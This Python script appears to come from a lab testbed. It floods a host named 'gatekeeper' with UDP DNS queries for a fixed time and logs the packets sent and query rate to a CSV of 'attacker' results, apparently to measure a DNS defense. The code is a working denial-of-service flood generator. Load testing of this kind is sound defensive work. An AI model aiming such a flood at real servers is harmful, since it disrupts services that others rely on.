import csv
import os
import socket
import time
from datetime import datetime

from dnslib import DNSRecord


def flood(
    target: str = "gatekeeper",
    port: int = 53,
    qname: str = "testdomain.com",
    duration: float = 10.0,
    label: str = "baseline_with_gk",
    output_file: str = "attacker_results.csv",
) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    query = DNSRecord.question(qname, qtype="A")
    payload = query.pack()

    start = time.time()
    end = start + duration
    sent = 0

    while time.time() < end:
        try:
            sock.sendto(payload, (target, port))
            sent += 1
        except Exception:
            continue

    stop = time.time()
    elapsed = max(stop - start, 1e-6)
    qps = sent / elapsed

    sock.close()

    file_exists = os.path.exists(output_file)
    with open(output_file, "a", newline="") as f:
        writer = csv.writer(f)
        if not file_exists:
            writer.writerow(
                [
                    "timestamp",
                    "label",
                    "target",
                    "port",
                    "qname",
                    "duration_s",
                    "packets_sent",
                    "approx_qps",
                ]
            )
        writer.writerow(
            [
                datetime.utcnow().isoformat(),
                label,
                target,
                port,
                qname,
                f"{elapsed:.3f}",
                sent,
                f"{qps:.1f}",
            ]
        )

    print(
        f"[attacker] label={label} target={target}:{port} "
        f"sent={sent} in {elapsed:.3f}s (~{qps:.1f} qps)"
    )
